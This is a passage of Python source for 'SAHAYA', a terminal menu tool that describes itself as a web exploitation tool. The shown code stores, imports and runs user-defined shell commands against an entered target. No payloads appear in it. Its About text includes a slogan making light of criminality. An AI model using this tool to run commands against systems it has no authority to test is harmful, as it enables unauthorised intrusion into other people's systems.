                lines.append(f"  Cmd: {info.get('cmd')}")
                lines.append(f"  Last target: {info.get('last_target','')}")
                lines.append(f"  Last run : {info.get('last_run','')}")
                lines.append("-"*30)
            self.view_text(f"Commands: {cat}", "\n".join(lines))
        buttons = [urwid.Button(c, lambda b, cc=c: show_cat(cc)) for c in cats]
        buttons.append(urwid.Button("Back", lambda b: self.manage_custom_commands()))
        pile = urwid.Pile(buttons)
        self.main_loop.widget = urwid.LineBox(urwid.Filler(pile, valign='top'), title="Choose category to list")

    def run_custom_command_menu(self):
        cats = list(self.custom_commands.get("categories", {}).keys())
        if not cats:
            self.show_error_dialog("No categories/commands")
            return
        def pick_cat(cat):
            entries = self.custom_commands["categories"].get(cat, {})
            if not entries:
                self.show_error_dialog("No commands")
                return
            def run_cmd(name):
                entry = entries.get(name)
                if not entry:
                    self.show_error_dialog("Not found")
                    return
                def got_target(targ):
                    if not targ.strip():
                        self.show_error_dialog("Target required for this command")
                        return
                    cmd = entry["cmd"].replace("{target}", targ.strip())
                    entry["last_target"] = targ.strip()
                    entry["last_run"] = datetime.now().isoformat()
                    self.save_custom_commands()
                    threading.Thread(target=lambda: self.execute_command(cmd, timeout=900, label=f"Custom:{name}"), daemon=True).start()
                    self.show_main_menu()
                default = entry.get("last_target","") or self.target or ""
                self.show_input_dialog("Run Command", "Enter target (will replace {target})", got_target, default_text=default)
            btns = [urwid.Button(nm, lambda b, nm=nm: run_cmd(nm)) for nm in entries.keys()]
            btns.append(urwid.Button("Back", lambda b: self.run_custom_command_menu()))
            self.main_loop.widget = urwid.LineBox(urwid.Filler(urwid.Pile(btns), valign='top'), title=f"Choose command in {cat}")
        btns = [urwid.Button(c, lambda b, cc=c: pick_cat(cc)) for c in cats]
        btns.append(urwid.Button("Back", lambda b: self.manage_custom_commands()))
        self.main_loop.widget = urwid.LineBox(urwid.Filler(urwid.Pile(btns), valign='top'), title="Select category")

    def delete_custom_command_menu(self):
        cats = list(self.custom_commands.get("categories", {}).keys())
        if not cats:
            self.show_error_dialog("No categories")
            return
        def pick_cat(cat):
            entries = self.custom_commands["categories"].get(cat, {})
            if not entries:
                self.show_error_dialog("No commands")
                return
            def do_delete(name):
                def confirm(ans):
                    if ans.strip().lower()=="yes":
                        del self.custom_commands["categories"][cat][name]
                        if not self.custom_commands["categories"][cat]:
                            del self.custom_commands["categories"][cat]
                        self.save_custom_commands()
                        self.update_output(f"Deleted {name}")
                        self.show_main_menu()
                    else:
                        self.show_main_menu()
                self.show_input_dialog("Confirm Delete", f"Type 'yes' to delete {name}", confirm, default_text="no")
            btns = [urwid.Button(nm, lambda b, nm=nm: do_delete(nm)) for nm in entries.keys()]
            btns.append(urwid.Button("Back", lambda b: self.delete_custom_command_menu()))
            self.main_loop.widget = urwid.LineBox(urwid.Filler(urwid.Pile(btns), valign='top'), title=f"Delete command in {cat}")
        btns = [urwid.Button(c, lambda b, cc=c: pick_cat(cc)) for c in cats]
        btns.append(urwid.Button("Back", lambda b: self.manage_custom_commands()))
        self.main_loop.widget = urwid.LineBox(urwid.Filler(urwid.Pile(btns), valign='top'), title="Select category to delete")

    def export_commands_prompt(self):
        out = os.path.join(self.saved_dir, f"custom_commands_{timestamp()}.json")
        try:
            with open(out, "w", encoding="utf-8") as f:
                json.dump(self.custom_commands, f, indent=2)
            self.update_output(f"Exported commands to {out}")
        except Exception as e:
            self.update_output(f"Export failed: {e}")
        self.show_main_menu()

    def import_commands_prompt(self):
        def got_path(p):
            if not p.strip():
                self.show_error_dialog("Path required")
                return
            if not os.path.exists(p):
                self.show_error_dialog("File not found")
                return
            try:
                with open(p, "r", encoding="utf-8") as f:
                    data = json.load(f)
                for cat, cmds in data.get("categories", {}).items():
                    self.custom_commands.setdefault("categories", {}).setdefault(cat, {})
                    for name, info in cmds.items():
                        if name in self.custom_commands["categories"][cat]:
                            continue
                        self.custom_commands["categories"][cat][name] = info
                self.save_custom_commands()
                self.update_output("Imported commands (duplicates skipped)")
                self.show_main_menu()
            except Exception as e:
                self.show_error_dialog(f"Import failed: {e}")
        self.show_input_dialog("Import JSON", "Enter path to JSON file to import", got_path, default_text="")

    # ---------------------------
    # Small helper to show simple menus
    # ---------------------------
    def _show_simple_menu(self, title, items):
        buttons = []
        for lbl, cb in items:
            buttons.append(urwid.AttrMap(urwid.Button(lbl, cb), 'menu', focus_map='menu_focus'))
        pile = urwid.Pile(buttons)
        self.main_loop.widget = urwid.LineBox(urwid.Filler(pile, valign='top'), title=title)

    # ---------------------------
    # About / Info
    # ---------------------------
    def show_about(self):
        """Show about dialog"""
        about_text = f"""SAHAYA v{self.version}\nWeb Exploitation tool\n\nFeatures:\n- Network scanning and enumeration\n- Web application testing\n- Vulnerability assessment\n- Automated comprehensive scans\n- Custom command management\n- Detailed reporting\n\nAuthor: The Divine Father of All Creatures\n\nRemember:Being A Criminal Does Not Necessarily Make You A Bad Person\n\nAny-Bug? It's a feature"""
        self.view_text("About", about_text)

# helper to raise exceptions to exit loop
def raise_(ex):
    raise ex


# ---------------------------
# Entry point
# ---------------------------
if __name__ == "__main__":
    try:
        tool = SahayaTool()
        # CLI flags: --install, --uninstall for convenience
        if len(sys.argv) > 1:
            if sys.argv[1] == "--install":
                tool.install()
                sys.exit(0)
            elif sys.argv[1] == "--uninstall":
                tool.uninstall()
                sys.exit(0)
        tool.run()
    except KeyboardInterrupt:
        print("\nSahaya terminated by user. Goodbye!")
    except Exception as e:
        print(f"Fatal error: {str(e)}")
        sys.exit(1)
